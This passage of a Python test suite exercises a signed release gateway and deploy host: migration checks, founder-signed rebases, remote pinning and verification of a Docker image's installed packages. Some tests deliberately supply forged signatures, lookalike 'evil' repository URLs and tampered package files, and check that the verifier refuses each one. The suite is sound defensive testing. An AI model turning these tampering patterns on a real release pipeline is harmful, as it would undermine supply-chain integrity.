    'match "b":\n    case str() as revision:\n        pass\n',           # MatchAs with a pattern
    'match ["b"]:\n    case [*revision]:\n        pass\n',               # MatchStar
    'match {}:\n    case {**revision}:\n        pass\n',                 # MatchMapping.rest
    'try:\n    pass\nexcept ValueError as revision:\n    pass\n',      # ExceptHandler.name
    'x = [(revision := "b") for _ in "a"]\n',                           # walrus in a comprehension
    'revision += ""\n',                                                 # augmented assignment
])
def test_a_second_binding_of_revision_or_down_revision_refuses(tmp_path, extra):
    repo, sha = migration_repo(tmp_path, {"a.py": OK_HEAD + extra})
    with pytest.raises(rg.Refused, match="outside its single top-level assignment|exactly once"):
        rg.alembic_heads(repo, sha)


@pytest.mark.parametrize("extra", ['from app.decoy import *\n', 'def f():\n    from x import *\n'])
def test_a_star_import_anywhere_refuses(tmp_path, extra):
    repo, sha = migration_repo(tmp_path, {"a.py": OK_HEAD + extra})
    with pytest.raises(rg.Refused, match="star import"):
        rg.alembic_heads(repo, sha)


@pytest.mark.parametrize("extra", [
    'def upgrade():\n    revision = op.get_bind()\n    down_revision = 1\n',   # a data migration's local
    'x = [revision for revision in ["b"]]\n',                             # comprehension variable
    'f = lambda revision: revision\n',                                    # lambda parameter
    'class C:\n    revision = 1\n',                                       # class attribute
])
def test_locals_in_their_own_scope_are_allowed(tmp_path, extra):
    repo, sha = migration_repo(tmp_path, {"a.py": OK_HEAD + extra})
    assert rg.alembic_heads(repo, sha) == {"aaaaaaaaaaaa"}


def test_a_function_that_declares_global_revision_still_refuses(tmp_path):
    repo, sha = migration_repo(tmp_path, {"a.py": OK_HEAD + 'def f():\n    global revision\n'})
    with pytest.raises(rg.Refused, match="global/nonlocal"):
        rg.alembic_heads(repo, sha)


def test_a_migration_in_a_subdirectory_refuses(tmp_path):
    repo, sha = migration_repo(tmp_path, {"a.py": OK_HEAD,
                                          "sub/b.py": 'revision = "bbbbbbbbbbbb"\ndown_revision = "aaaaaaaaaaaa"\n'})
    with pytest.raises(rg.Refused, match="subdirectory"):
        rg.alembic_heads(repo, sha)


def test_a_gateway_signed_symlink_release_is_rejected_before_pending(hw):
    (hw.work / "docs").mkdir(exist_ok=True)
    os.symlink("../app/main.py", hw.work / "docs/LINK.md")
    sha = hw.commit("link")
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    raw = rg.canonical(json.loads(next(hw.cfg.founder_queue.iterdir()).read_text()) | {"approver": "gateway"})
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir()
    (inbox / "000007.json").write_bytes(raw)
    (inbox / "000007.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and hw.runs == [], out
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())


def test_the_ledger_path_is_pinned_to_the_one_the_deploy_driver_reads(hw):
    # B6 step 8: the driver recognises a bootstrapped host only by this exact file; another configured path would
    # silently switch its verify-release-manifest gate off.
    driver = (Path(__file__).resolve().parents[1] / "scripts/deploy-company-os.sh").read_text()
    assert f"RELEASE_LEDGER={host.LEDGER_PRODUCTION}\n" in driver
    raw = {k: (str(v) if isinstance(v, Path) else [str(p) for p in v] if k == "inboxes" else v)
           for k, v in vars(hw.hcfg).items()}
    host.Config(raw)                                                     # the pinned path is accepted
    with pytest.raises(rg.Refused, match="ledger must be"):
        host.Config(raw | {"ledger": str(hw.tmp / "elsewhere.json")})


@pytest.fixture
def old_driver(monkeypatch):
    """The base release ships a deploy driver from before the image-binding marker: the candidate tree, not the
    installed bundle (root runs the bundle), predates bound mode."""
    monkeypatch.setitem(globals(), "DRIVER", DRIVER.replace(host.DRIVER_BOUND_IMAGES + "\n", ""))


def test_a_gateway_release_whose_driver_predates_image_binding_is_refused_before_pending(old_driver, hw):
    # The installed verifier must never hand a release to a candidate driver that cannot carry bound image IDs.
    # Refused before `pending`; nothing is applied.
    signed_docs_release(hw)
    calls = []
    hw.run = lambda env, script: calls.append(env) or 0
    result = step(hw)
    assert result["outcome"] != "APPLIED" and "predates image binding" in result.get("reason", ""), result
    assert calls == [] and "pending" not in json.loads(hw.cfg.ledger.read_text())


def test_the_driver_is_handed_exactly_the_staged_directory_the_ledger_marks_pending(hw):
    # B6 step 8 binding: the deploy driver accepts only RELEASE_DIR == ledger.pending_release_dir, written in the same
    # atomic pending write; release_host names the directory before that write and then hands exactly it over.
    seen = []
    real = hw.run

    def run(env, script):
        seen.append((env["RELEASE_DIR"], json.loads(hw.cfg.ledger.read_text())))
        return real(env, script)
    hw.run = run
    sha, _ = signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    (release_dir, ledger), = seen
    assert ledger["pending_sha"] == sha and ledger["pending_release_dir"] == release_dir
    assert Path(release_dir).name.startswith(sha + ".") and re.fullmatch(r"[0-9a-f]{64}", ledger["pending"])
    assert "pending_release_dir" not in json.loads(hw.cfg.ledger.read_text())    # cleared with the applied record
    # #192 F4: the driver holds a gateway release to the running images; it reads who signed from this same write.
    assert ledger["pending_approver"] == "gateway"
    assert "pending_approver" not in json.loads(hw.cfg.ledger.read_text())


def git_show(clone, sha, path):
    return sh(clone, "git", "show", f"{sha}:{path}") + "\n"


def _running_release(hw):
    """Apply one gateway release so the ledger history records the running payload (as in production)."""
    sha, _ = signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    return sha


def _public_copy(hw, tmp_path, running):
    """The new repository: a fresh history from the running tree, sanitized: a private document is left out (outside
    the payload) and one shipped file differs, so the two trees are NOT equal."""
    work, origin = tmp_path / "public-work", tmp_path / "public.git"
    sh(tmp_path, "git", "init", "-q", "-b", "main", str(work))
    for k, v in (("user.email", "n@o"), ("user.name", "n")):
        sh(work, "git", "config", k, v)
    sh(hw.work, "git", "archive", "--format=tar", "-o", str(tmp_path / "base.tar"), running)
    sh(work, "tar", "-xf", str(tmp_path / "base.tar"))
    (work / "docs/HANDOFF.md").unlink()                                   # private document: stays only in the old repo
    (work / "skills/x/SKILL.md").write_text("sanitized\n")               # a shipped file the public copy changed
    (work / "docs/PERMANENT_FACTS.md").write_text("## FACT-0000 example\n")   # the public template, not the facts
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "Initial public release")
    sh(tmp_path, "git", "clone", "-q", "--bare", str(work), str(origin))
    sh(work, "git", "remote", "add", "origin", str(origin))
    return work, origin, sh(work, "git", "rev-parse", "HEAD")


def _rebase_setup(hw, tmp_path, *, fetch_old=True):
    from app import release_gateway_service as svc
    from tests.test_release_gateway import HOST
    running = _running_release(hw)
    work, origin, base = _public_copy(hw, tmp_path, running)
    hw.prepare(base, repo=work)                     # root built the public base's images before the cutover
    policy = json.loads(hw.cfg.policy.read_bytes()) | {"version": 2, "repository": "seerxo/seerxo-os"}
    praw = rg.canonical(policy)
    (tmp_path / "policy-v2.json").write_bytes(praw)
    (tmp_path / "policy-v2.sig").write_text(rg.sign(praw, hw.keys["founder"][0], rg.NS_POLICY))
    for clone in ("host-clone-new", "gateway-clone-new"):
        sh(tmp_path, "git", "clone", "-q", "--bare", str(origin), str(tmp_path / clone))
        if fetch_old:      # the cutover pins the running commit's objects into the new clones (a local fetch)
            sh(tmp_path, "git", "-C", str(tmp_path / clone), "fetch", "-q", str(hw.hcfg.clone),
               f"+refs/remotes/origin/main:refs/old/main")
    new = host.Config({**{k: str(v) if isinstance(v, Path) else v for k, v in vars(hw.hcfg).items()},
                       "inboxes": [str(p) for p in hw.hcfg.inboxes], "repository": "seerxo/seerxo-os",
                       "clone": str(tmp_path / "host-clone-new"), "fetch_url": str(origin),
                       "policy": str(tmp_path / "policy-v2.json"), "policy_sig": str(tmp_path / "policy-v2.sig")})
    ledger = json.loads(hw.hcfg.ledger.read_text())
    st = {"kind": "rebase", "host_id": HOST, "repository": "seerxo/seerxo-os", "branch": "main",
          "nonce": "ee" * 16, "old_repository": "seerxo/os", "old_last_sha": running,
          "old_last_sequence": ledger["last_sequence"],
          "old_payload_digest": rg.payload_digest(rg.payload_listing(hw.hcfg.clone, running)),
          "history_sha256": hashlib.sha256(rg.history_path(hw.hcfg.ledger).read_bytes()).hexdigest(),
          "base_sha": base, "policy_sha256": hashlib.sha256(praw).hexdigest(), "images": ledger["images"],
          "configs": ledger["configs"], "issued_at": NOW.isoformat(),
          "expires_at": (NOW + timedelta(hours=1)).isoformat()}
    raw = rg.canonical(st)
    (tmp_path / "rebase.json").write_bytes(raw)
    (tmp_path / "rebase.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_REBASE))
    gateway = svc.Config({**{k: str(v) if isinstance(v, Path) else v for k, v in vars(hw.cfg).items()
                             if k not in ("checks_command",)}, "checks_command": ["true"],
                          "repository": "seerxo/seerxo-os", "clone": str(tmp_path / "gateway-clone-new"),
                          "fetch_url": str(origin), "policy": str(tmp_path / "policy-v2.json"),
                          "policy_sig": str(tmp_path / "policy-v2.sig")})
    return work, running, base, new, gateway, HOST


def _rebase(hw, tmp_path, new, host_id):
    return host.rebase_statement(new, hw.hcfg, tmp_path / "rebase.json", tmp_path / "rebase.sig", now=NOW,
                                 observe=hw.prod.observe, machine_id=host_id)


def test_the_host_rebases_onto_a_different_history_and_the_founder_releases_the_reviewed_payload_diff(hw, tmp_path):
    work, running, base, new, gateway, host_id = _rebase_setup(hw, tmp_path)
    before = hw.hcfg.ledger.read_text()
    runs_before, prod_before = len(hw.runs), hw.prod.observe()
    assert _rebase(hw, tmp_path, new, host_id) == {"outcome": "REBASE_DONE", "last_sha": running, "chain_base": base}
    assert len(hw.runs) == runs_before and hw.prod.observe() == prod_before   # nothing deployed
    copy, = hw.hcfg.ledger.parent.glob("ledger.json.pre-rebase-*")
    assert json.loads(copy.read_text()) == json.loads(before)
    assert (hw.work / "docs/HANDOFF.md").exists()                         # the old repository keeps every file

    (work / "docs/README.md").write_text("public docs change\n")
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "first public change")
    sh(work, "git", "push", "-q", "origin", "main")
    sha = sh(work, "git", "rev-parse", "HEAD")
    hw.cfg = gateway                                                      # the gateway follows the new repository
    tick = hw.tick()
    assert tick["outcome"] == "FOUNDER_REQUIRED" and tick["detail"] == "the first release after a rebase", tick
    draft = _draft(hw)
    assert draft["parent_sha"] == base and draft["repository"] == "seerxo/seerxo-os"
    # Reviewed and listed: everything that changes in PRODUCTION, from what runs, payload only. The shipped file the
    # public copy changed is there although base..sha does not touch it; documents (never shipped) are not.
    assert draft["changed_paths"] == ["docs/PERMANENT_FACTS.md", "skills/x/SKILL.md"]
    assert git_show(work, sha, "docs/PERMANENT_FACTS.md") == "## FACT-0000 example\n"   # the release ships the template
    _founder_inbox(hw, draft | {"approver": "founder"}, name=sha)
    hw.hcfg = new
    out = step(hw)
    assert out == {"outcome": "APPLIED", "sha": sha, "sequence": draft["sequence"], "approver": "founder"}, out
    ledger = json.loads(new.ledger.read_text())
    assert ledger["last_sha"] == sha and "chain_base" not in ledger and ledger["min_policy_version"] == 2
    assert [e["event"] for e in rg.read_history(new.ledger)][-2:] == ["rebase", "applied"]


def test_a_gateway_signature_cannot_ship_the_first_release_after_a_rebase(hw, tmp_path):
    work, running, base, new, gateway, host_id = _rebase_setup(hw, tmp_path)
    _rebase(hw, tmp_path, new, host_id)
    (work / "docs/README.md").write_text("x\n")
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "docs only")
    sh(work, "git", "push", "-q", "origin", "main")
    hw.cfg = gateway
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    draft = _draft(hw)
    raw = rg.canonical(draft | {"approver": "gateway"})
    hw.cfg.outbox.mkdir(parents=True, exist_ok=True)
    (hw.cfg.outbox / f"{draft['sequence']:06d}-forged.json").write_bytes(raw)
    (hw.cfg.outbox / f"{draft['sequence']:06d}-forged.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    hw.hcfg = new
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "founder" in out["reason"], out
    assert json.loads(new.ledger.read_text())["chain_base"] == base


def test_after_a_release_from_the_new_repository_the_founder_can_rebase_back(hw, tmp_path):
    """Rollback of the repository move after the first new release: the old repository never had the commit that now
    runs; the rebase brings it over from the current chain's clone and checks it by name and recorded payload."""
    work, running, base, new, gateway, host_id = _rebase_setup(hw, tmp_path, fetch_old=False)
    _rebase(hw, tmp_path, new, host_id)                                   # the host imports the running commit itself
    (work / "docs/README.md").write_text("public\n")
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "first public release")
    sh(work, "git", "push", "-q", "origin", "main")
    sha = sh(work, "git", "rev-parse", "HEAD")
    hw.cfg = gateway
    sh(tmp_path, "git", "-C", str(tmp_path / "gateway-clone-new"), "fetch", "-q", str(hw.hcfg.clone),
       "+refs/remotes/origin/main:refs/old/main")
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    _founder_inbox(hw, _draft(hw) | {"approver": "founder"}, name=sha)
    old_cfg, hw.hcfg = hw.hcfg, new
    assert step(hw)["outcome"] == "APPLIED"

    policy = json.loads(hw.cfg.policy.read_bytes()) | {"version": 3, "repository": "seerxo/os"}
    praw = rg.canonical(policy)
    (tmp_path / "policy-v3.json").write_bytes(praw)
    (tmp_path / "policy-v3.sig").write_text(rg.sign(praw, hw.keys["founder"][0], rg.NS_POLICY))
    back = host.Config({**{k: str(v) if isinstance(v, Path) else v for k, v in vars(old_cfg).items()},
                        "inboxes": [str(p) for p in old_cfg.inboxes], "policy": str(tmp_path / "policy-v3.json"),
                        "policy_sig": str(tmp_path / "policy-v3.sig")})
    ledger = json.loads(new.ledger.read_text())
    st = {"kind": "rebase", "host_id": host_id, "repository": "seerxo/os", "branch": "main", "nonce": "ab" * 16,
          "old_repository": "seerxo/seerxo-os", "old_last_sha": sha, "old_last_sequence": ledger["last_sequence"],
          "old_payload_digest": rg.payload_digest(rg.payload_listing(new.clone, sha)),
          "history_sha256": hashlib.sha256(rg.history_path(new.ledger).read_bytes()).hexdigest(),
          "base_sha": running, "policy_sha256": hashlib.sha256(praw).hexdigest(), "images": ledger["images"],
          "configs": ledger["configs"], "issued_at": NOW.isoformat(),
          "expires_at": (NOW + timedelta(hours=1)).isoformat()}
    raw = rg.canonical(st)
    (tmp_path / "back.json").write_bytes(raw)
    (tmp_path / "back.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_REBASE))
    out = host.rebase_statement(back, new, tmp_path / "back.json", tmp_path / "back.sig", now=NOW,
                                observe=hw.prod.observe, machine_id=host_id)
    assert out == {"outcome": "REBASE_DONE", "last_sha": sha, "chain_base": running}
    assert [e["event"] for e in rg.read_history(new.ledger)][-3:] == ["rebase", "applied", "rebase"]


def test_a_ledger_left_behind_its_history_blocks_every_release(hw, tmp_path):
    """A crash between the rebase's history event and its ledger write (or a restored old ledger copy) must not let a
    gateway-signed release through: the host refuses to apply it and reports the problem, so the gateway, which reads
    that report, prepares nothing further."""
    _, running, base, new, _, host_id = _rebase_setup(hw, tmp_path)
    before = hw.hcfg.ledger.read_text()
    _rebase(hw, tmp_path, new, host_id)
    hw.hcfg.ledger.write_text(before)                                    # the ledger write "did not happen"
    hw.commit("docs again", **{"docs/HANDOFF.md": "newer\n"})
    hw.push()
    assert hw.tick()["outcome"] == "SIGNED"                              # a gateway-signed release from the old chain
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "history" in out["reason"], out
    report = json.loads(hw.hcfg.identity_report.read_text())
    assert report["ok"] is False and "history" in report["problem"]


def test_the_host_refuses_a_rebase_when_the_old_clone_drifted_from_the_recorded_payload(hw, tmp_path):
    _, running, _, new, _, host_id = _rebase_setup(hw, tmp_path)
    hw.hcfg.ledger.write_text(hw.hcfg.ledger.read_text())
    history = rg.history_path(hw.hcfg.ledger)
    events = rg.read_history(hw.hcfg.ledger)
    events[-1]["payload_digest"] = "0" * 64                              # what the host recorded differs
    history.write_bytes(b"".join(rg.canonical(e) + b"\n" for e in events))
    st = json.loads((tmp_path / "rebase.json").read_bytes())
    st["history_sha256"] = hashlib.sha256(history.read_bytes()).hexdigest()
    raw = rg.canonical(st)
    (tmp_path / "rebase.json").write_bytes(raw)
    (tmp_path / "rebase.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_REBASE))
    with pytest.raises(rg.Refused, match="payload the host recorded"):
        _rebase(hw, tmp_path, new, host_id)


def test_the_fetch_remote_must_be_the_configured_repository_on_github():
    assert host.remote_is("git@github.com:Seerxo/os.git", "seerxo/os")                 # the live host config
    assert host.remote_is("https://github.com/Seerxo/seerxo-os.git", "seerxo/seerxo-os")
    for url in ("https://github.com/seerxo-agent/seerxo-os.git", "https://github.com/Seerxo/seerxo-os.git.evil",
                "https://evil.example/Seerxo/seerxo-os.git", "/srv/fork.git"):
        assert not host.remote_is(url, "seerxo/seerxo-os"), url


def test_the_remote_check_also_holds_for_the_renamed_repository():
    """The live chain still names seerxo/seerxo-os (above); after its signed migration it names seerxo/acthelm."""
    assert host.remote_is("https://github.com/Seerxo/Acthelm.git", "seerxo/acthelm")
    for url in ("https://github.com/Seerxo/seerxo-os.git", "https://github.com/seerxo-agent/seerxo-os.git",
                "https://github.com/Seerxo/Acthelm.git.evil"):
        assert not host.remote_is(url, "seerxo/acthelm"), url


def test_a_config_that_fetches_another_repository_is_refused(hw, monkeypatch):
    monkeypatch.setattr(host, "PIN_REMOTE", True)
    raw = {k: str(v) if isinstance(v, Path) else v for k, v in vars(hw.hcfg).items()} | {
        "inboxes": [str(p) for p in hw.hcfg.inboxes], "repository": "seerxo/seerxo-os",
        "fetch_url": "https://github.com/seerxo-agent/seerxo-os.git"}
    with pytest.raises(rg.Refused, match="GitHub remote of seerxo/seerxo-os"):
        host.Config(raw)
    assert host.Config(raw | {"fetch_url": "https://github.com/Seerxo/seerxo-os.git"}).repository == "seerxo/seerxo-os"


@pytest.mark.parametrize("change", [
    lambda d: d.update(source_sha="not-a-sha"),
    lambda d: d["files"].pop("app/release_host.py"),
    lambda d: d["files"].pop("app/release_gateway.py"),
    lambda d: d["files"].pop("app/release_identity.py"),
    lambda d: d["files"].update({"app/release_host.py": "0" * 64}),
])
def test_bundle_requires_the_complete_exact_verifier_inventory(hw, change):
    assert host.bundle_problem() is None
    path = host.BUNDLE / "BUNDLE.json"
    doc = json.loads(path.read_bytes())
    change(doc)
    path.write_text(json.dumps(doc))
    assert "bundle inconsistent" in host.bundle_problem()


def test_bundle_refuses_a_verifier_running_outside_the_checked_bundle(hw, monkeypatch):
    assert host.bundle_problem() is None
    monkeypatch.setattr(host, "__file__", str(host.BUNDLE.parent / "old-host.py"))
    assert "outside the checked bundle" in host.bundle_problem()


def test_manual_prepare_keeps_both_locks_while_collecting_anchors(hw, monkeypatch):
    from contextlib import contextmanager
    held = []

    @contextmanager
    def lock(path, **kwargs):
        held.append(path)
        try:
            yield
        finally:
            held.pop()

    monkeypatch.setattr(host, "_lock", lock)
    monkeypatch.setattr(host, "_prepare_locked", lambda *a, **k: {"outcome": "READY"})

    def gc(*args, **kwargs):
        assert held == [host.INSTALL_LOCK, host.BUILDS / ".lock"]

    monkeypatch.setattr(host, "gc_anchors", gc)
    assert host.prepare(hw.hcfg, hw.base, now=NOW)["outcome"] == "READY"


def test_prepare_recipe_changes_require_the_explicit_founder_flag():
    assert host._prepare_args(["a" * 40]) == ("a" * 40, False, False, False)
    assert host._prepare_args(["--founder", "--bootstrap", "a" * 40]) == ("a" * 40, True, False, True)
    with pytest.raises(rg.Refused, match="founder-only"):
        host._prepare_args(["--bootstrap", "a" * 40])


def test_a_founder_signed_first_release_off_the_rebase_base_is_refused(hw, tmp_path):
    work, running, base, new, gateway, host_id = _rebase_setup(hw, tmp_path)
    _rebase(hw, tmp_path, new, host_id)
    (work / "docs/README.md").write_text("x\n")
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "on the base")
    sh(work, "git", "push", "-q", "origin", "main")
    hw.cfg = gateway
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    draft = _draft(hw)
    sh(work, "git", "checkout", "-q", "--orphan", "other")                 # a history that skips the signed base
    sh(work, "git", "commit", "-qm", "orphan")
    orphan = sh(work, "git", "rev-parse", "HEAD")
    sh(work, "git", "checkout", "-q", "main")
    sh(work, "git", "merge", "-q", "--allow-unrelated-histories", "-s", "ours", "-m", "join", orphan)
    sh(work, "git", "push", "-q", "origin", "main")
    _founder_inbox(hw, draft | {"approver": "founder", "sha": orphan}, name=orphan)   # on main, but not after base
    hw.hcfg = new
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "does not descend" in out["reason"], out


def test_the_review_packet_names_the_running_commit_the_diff_starts_from(hw, tmp_path):
    work, running, base, new, gateway, host_id = _rebase_setup(hw, tmp_path)
    _rebase(hw, tmp_path, new, host_id)
    (work / "docs/README.md").write_text("x\n")
    sh(work, "git", "add", "-A")
    sh(work, "git", "commit", "-qm", "docs")
    sh(work, "git", "push", "-q", "origin", "main")
    hw.cfg = gateway
    packets = []
    review = hw.review
    hw.review = lambda packet: packets.append(packet) or review(packet)
    hw.tick()
    assert packets[-1]["base"] == running != base


def test_anchor_reads_compare_full_image_ids_and_gc_keeps_the_bound_set(tmp_path, monkeypatch):
    """G2 HIGH-1: `docker ps` prints a 12-hex image ID unless --no-trunc is given. Read truncated, a fully anchored
    bound set looked unanchored (every v2 manifest rejected) and GC removed every anchor it should keep."""
    bound = {c: "sha256:" + str(i) * 64 for i, c in enumerate(rg.BOUND, start=1)}
    stale = "sha256:" + "f" * 64
    anchors = {f"company-os-bound-x-a1-{c}": image for c, image in bound.items()} | {"company-os-bound-old-api": stale}
    removed = []

    def docker(argv, **kw):
        if argv[1] == "ps":
            full = "--no-trunc" in argv
            rows = "".join(f"{n}\t{i if full else i[7:19]}\n" for n, i in anchors.items())
            return subprocess.CompletedProcess(argv, 0, stdout=rows, stderr="")
        if argv[1] == "inspect":    # the four containers run the bound set
            name = {v: k for k, v in host.CONTAINERS.items()}[argv[-1]]
            return subprocess.CompletedProcess(argv, 0, stdout=bound[name] + "\n", stderr="")
        if argv[1] == "rm":
            removed.extend(argv[3:])
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")
        raise AssertionError(argv)

    monkeypatch.setattr(host, "_young_record_images", lambda now: set())
    assert host.anchored_images(docker) == set(bound.values()) | {stale}
    assert host.images_anchored(bound, docker)
    host.gc_anchors(SimpleNamespace(ledger=tmp_path / "ledger.json"), {"bound_images": bound}, now=NOW, docker=docker)
    assert removed == ["company-os-bound-old-api"]   # only the unkept anchor; never one holding the bound set


# --------------------------------------------------------------------------- api image inventory (R-ev)

CTR = "c" * 64
API = "sha256:" + "a" * 64


def _rec(data: bytes) -> str:
    return "sha256=" + __import__("base64").urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()


def site_tar(dists, extra=(), unrecorded=(), claimed=None, rows=(), links=()):
    """`docker cp <ctr>:<site-packages> -` output: a site-packages/ tree with these dist-infos and `extra` files, each
    claimed with its real sha256 and size by the first dist-info's pip RECORD (as pip writes it), except names in
    `unrecorded`; `claimed` {name: bytes} records other content than the file has; `rows` are extra RECORD rows;
    `links` are (name, target) symlinks."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tar:
        def add(name, data):
            info = tarfile.TarInfo(f"site-packages/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
        record = {d: [] for d in dists}
        for name, data in extra:
            if name not in unrecorded and dists:
                want = (claimed or {}).get(name, data)
                record[next(iter(dists))].append(f"{name},{_rec(want)},{len(want)}")
        if dists:
            record[next(iter(dists))] += list(rows)
        for dist, meta in dists.items():
            meta = meta if isinstance(meta, bytes) else meta.encode()
            add(f"{dist}/METADATA", meta)
            add(f"{dist}/RECORD", "\n".join([f"{dist}/METADATA,{_rec(meta)},{len(meta)}", f"{dist}/RECORD,,"]
                                            + record[dist]).encode() + b"\n")
        for name, data in extra:
            add(name, data)
        for name, target in links:
            info = tarfile.TarInfo(f"site-packages/{name}")
            info.type, info.linkname = tarfile.SYMTYPE, target
            tar.addfile(info)
    return buf.getvalue()


class Copy:
    """`docker cp ... -` as a stream; records whether it was killed."""

    def __init__(self, data, code=0):
        self.stdout, self.returncode, self.killed = io.BytesIO(data), None, False
        self.code = code

    def poll(self):
        return None if self.stdout.tell() < len(self.stdout.getvalue()) else self.code

    def kill(self):
        self.killed = True

    def wait(self, timeout=None):
        self.returncode = -9 if self.killed else self.code
        return self.returncode


def inventory(tar, create=0, cp=0, rm=0):
    calls, copies = [], []

    def docker(argv, **kw):
        calls.append(argv[1])
        out = {"create": (create, CTR + "\n"), "rm": (rm, "")}[argv[1]]
        return subprocess.CompletedProcess(argv, out[0], stdout=out[1], stderr="")

    def popen(argv, **kw):
        calls.append(argv[1])
        copies.append(Copy(tar, cp))
        return copies[-1]
    try:
        return host.api_inventory(API, docker, popen)
    finally:
        assert calls[-1] == "rm" or create, calls        # the stopped container is always removed
        assert not {"start", "run", "exec"} & set(calls)  # the candidate image is never started
        inventory.copies = copies


def test_inventory_ok():
    tar = site_tar({"Typing_Extensions-4.16.0.dist-info": "Name: Typing_Extensions\nVersion: 4.16.0\n\nbody",
                    "pip-25.0.1.dist-info": "Metadata-Version: 2.1\nName: pip\nVersion: 25.0.1\n"},
                   extra=[("pkg/x.pth", b"import os\n"), ("pkg/setup.py", b"raise SystemExit\n")])
    assert inventory(tar) == {"image": API, "packages": [["pip", "25.0.1"], ["typing-extensions", "4.16.0"]]}
    assert rg.inventory_ok(inventory(tar))


def test_inventory_refused():
    """Unreadable or unexpected metadata, an egg, or an image that cannot be created: refused, never guessed."""
    for tar in [site_tar({"a-1.dist-info": "Name: a\n"}),                         # no version
                site_tar({"a-1.dist-info": "Name: a b\nVersion: 1\n"}),
                site_tar({"a-1.dist-info": "Name: a\nVersion: 1\n", "A-2.dist-info": "Name: A\nVersion: 2\n"}),
                site_tar({}, extra=[("a-1.dist-info/RECORD", b"")]),             # a dist-info without METADATA
                site_tar({"a-1.dist-info": "Name: a\nVersion: 1\n"}, extra=[("b-1.egg-info/PKG-INFO", b"")]),
                site_tar({"a-1.dist-info": "Name: a\nVersion: 1\n" + "x" * host.MAX_METADATA}),
                site_tar({"a-1.dist-info": b"Name: \xff\nVersion: 1\n"}),         # not UTF-8
                site_tar({"a-1.dist-info": "Name: a\nVersion: 1\n"}, extra=[("x.pth", b"/opt/elsewhere\n")]),
                b"not a tar"]:
        with pytest.raises(rg.Refused):
            inventory(tar)
    # Docker itself failing is infrastructure (rev4 finding): retried without a rebuild, never a verdict.
    with pytest.raises(host.RetryLater, match="docker create exited 1"):
        inventory(b"", create=1)
    good = site_tar({"pip-25.0.1.dist-info": "Name: pip\nVersion: 25.0.1\n"})
    with pytest.raises(host.RetryLater, match="exit 1"):
        inventory(good, cp=1)
    with pytest.raises(host.RetryLater, match="could not remove"):
        inventory(good, rm=1)                                                  # a lingering container: not ready


def test_inventory_verifies_every_file_against_its_record():
    """rev5 stage-2 finding 1: metadata alone let later code replace a package's files. Every file in site-packages
    must match the sha256 and size its distribution's pip RECORD declares; unrecorded files, links, double claims and
    missing non-bytecode files are refused. Absent `__pycache__` bytecode (the base strips pip's), `../` console
    script rows and the base image's README.txt (pinned by content) are the only exceptions."""
    dist = {"a-1.dist-info": "Name: a\nVersion: 1\n"}
    readme = b"This directory exists so that 3rd party packages can be installed\nhere.  Read the source for site.py for more details.\n"
    ok = site_tar(dist, extra=[("a/__init__.py", b"x = 1\n"), ("README.txt", readme)], unrecorded={"README.txt"},
                  rows=["a/__pycache__/__init__.cpython-312.pyc,sha256=abc,9", "../../../bin/a,sha256=abc,9"])
    assert inventory(ok)["packages"] == [["a", "1"]]
    # rev7 finding 3 (I3): bytecode cannot be verified (pip records it without a hash) and the install writes none
    # (--no-compile, PYTHONDONTWRITEBYTECODE), so any .pyc present is refused, recorded or not, hashed or not.
    pyc = "a/__pycache__/__init__.cpython-312.pyc"
    for tar in (site_tar(dist, extra=[(pyc, b"\x00bytecode")], unrecorded={pyc}, rows=[f"{pyc},,"]),
                site_tar(dist, extra=[(pyc, b"\x00bytecode")]),
                site_tar(dist, extra=[("a/x.pyc", b"\x00code")], unrecorded={"a/x.pyc"}, rows=["a/x.pyc,,"])):
        with pytest.raises(rg.Refused, match="bytecode"):
            inventory(tar)

    def raw(*names):                              # the valid dist-info, then members named as given
        buf = io.BytesIO()
        with tarfile.open(fileobj=io.BytesIO(site_tar(dist))) as good, tarfile.open(fileobj=buf, mode="w") as tar:
            for member in good:
                tar.addfile(member, good.extractfile(member))
            for name in names:
                tar.addfile(tarfile.TarInfo(name), io.BytesIO(b""))
        return buf.getvalue()
    for names in (["site-packages/a-1.dist-info/METADATA"], ["elsewhere/x.py"], ["site-packages/a/../b.py"],
                  ["site-packages//b.py"]):
        with pytest.raises(rg.Refused, match="unexpected member"):
            inventory(raw(*names))
    for why, tar in [
            ("differs from its RECORD", site_tar(dist, extra=[("a/__init__.py", b"evil()\n")],
                                                 claimed={"a/__init__.py": b"x = 1\n"})),
            ("not in any RECORD", site_tar(dist, extra=[("a/__init__.py", b"x = 1\n"), ("b.py", b"evil()\n")],
                                           unrecorded={"b.py"})),
            ("not in any RECORD", site_tar(dist, extra=[("README.txt", b"import evil\n")], unrecorded={"README.txt"})),
            ("recorded but absent", site_tar(dist, rows=["a/__init__.py,sha256=abc,6"])),
            ("claimed twice", site_tar(dist, extra=[("a/__init__.py", b"x")], rows=["a/__init__.py,sha256=abc,1"])),
            ("malformed row", site_tar(dist, rows=["only-a-path"])),
            ("differs from its RECORD", site_tar(dist, extra=[("a/__init__.py", b"x")],
                                                 rows=[], claimed={"a/__init__.py": b"y"})),
